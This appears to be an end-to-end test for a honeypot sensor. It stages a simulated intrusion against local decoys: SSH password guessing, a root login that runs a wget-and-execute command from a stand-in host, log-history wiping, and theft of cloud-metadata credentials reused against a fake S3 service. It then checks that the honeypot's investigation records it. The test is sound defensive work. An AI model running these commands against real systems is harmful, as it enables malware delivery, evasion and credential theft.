"""Attack a running sensor and investigate what it recorded, as an operator would."""

import asyncio
import json
import os
import signal
import subprocess
import sys
from pathlib import Path

import boto3
from botocore.config import Config

from honeypot.deception.remote.ssh._compat import asyncssh
from tests.end_to_end.test_run import honeypot, wait_until_healthy
from tests.helpers import exchange, free_port

HOST = "127.0.0.1"
CREDENTIALS = "/latest/meta-data/iam/security-credentials/"


async def _log_in(port: int, password: str, *commands: str) -> bool:
    try:
        async with asyncssh.connect(
            HOST,
            port,
            known_hosts=None,
            client_keys=None,
            agent_path=None,
            config=None,
            username="root",
            password=password,
        ) as connection:
            for command in commands:
                await connection.run(command, check=False)
            return True
    except asyncssh.PermissionDenied:
        return False


async def _get(port: int, path: str) -> str:
    request = f"GET {path} HTTP/1.1\r\nHost: a\r\nConnection: close\r\n\r\n"
    return (await exchange(port, request.encode())).decode().partition("\r\n\r\n")[2]


async def _attack(ssh: int, metadata: int) -> dict[str, str]:
    for number in range(5):
        assert not await _log_in(ssh, f"guess{number}")
    assert await _log_in(
        ssh, "toor", "uname -a", "cd /tmp; wget http://45.0.0.1/x.sh; sh x.sh", "history -c"
    )
    role = (await _get(metadata, CREDENTIALS)).split()[0]
    credentials: dict[str, str] = json.loads(await _get(metadata, CREDENTIALS + role))
    return credentials


def test_an_attack_becomes_one_investigation(tmp_path: Path) -> None:
    ports = {name: free_port() for name in ("ssh", "cloud-metadata", "s3")}
    assert len(set(ports.values())) == 3
    settings = {
        "ssh": {
            "host_key_types": ["ed25519"],
            "credentials": [{"username": "root", "password": "toor"}],
        }
    }
    config = {
        "health": {"status_file": "data/status.json"},
        "telemetry": {"sinks": [{"type": "sqlite", "path": "data/honeypot.db"}]},
        "honeypots": [
            {
                "plugin": name,
                "listen": [{"host": HOST, "port": port}],
                "settings": settings.get(name, {}),
            }
            for name, port in ports.items()
        ],
    }
    (tmp_path / "honeypot.yaml").write_text(json.dumps(config))
    process = subprocess.Popen(
        [sys.executable, "-m", "honeypot", "run", "-c", "honeypot.yaml"],
        cwd=tmp_path,
        env={**os.environ, "PYTHONUNBUFFERED": "1"},
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        text=True,
    )
    try:
        wait_until_healthy(process, tmp_path)
        key = asyncio.run(_attack(ports["ssh"], ports["cloud-metadata"]))
        client = boto3.client(
            "s3",
            endpoint_url=f"http://{HOST}:{ports['s3']}",
            aws_access_key_id=key["AccessKeyId"],
            aws_secret_access_key=key["SecretAccessKey"],
            aws_session_token=key["Token"],
            region_name="us-east-1",
            config=Config(retries={"max_attempts": 1}),
        )
        assert client.list_buckets()["Buckets"]
        client.close()
    finally:
        process.send_signal(signal.SIGTERM)
        output, _ = process.communicate(timeout=30)
    assert process.returncode == 0, output

    listed = honeypot("investigations", "list", "-c", "honeypot.yaml", "--json", cwd=tmp_path)
    (record,) = (json.loads(line) for line in listed.stdout.splitlines())
    assert record["instances"] == ["ssh", "cloud-metadata", "s3"]
    assert {
        "password-guessing",
        "command-sequence",
        "malware-delivery",
        "evasion",
        "credential-access",
        "canary-use",
        "lateral-movement",
        "service-discovery",
    } <= {item["name"] for item in record["behaviours"]}
    assert {"T1110.001", "T1105", "T1070.003", "T1552.005", "T1078"} <= {
        item["id"] for item in record["techniques"]
    }
    assert record["score"]["priority"] == "critical"
    assert {"type": "url", "value": "http://45.0.0.1/x.sh"} in record["indicators"]
    reasons = [reason for link in record["links"] for reason in link["reasons"]]
    assert f"used the token metadata-aws-key that cloud-metadata gave to {HOST}" in reasons

    shown = honeypot("investigations", "show", record["id"], "-c", "honeypot.yaml", cwd=tmp_path)
    assert shown.returncode == 0, shown.stderr
    assert "why this score:" in shown.stdout
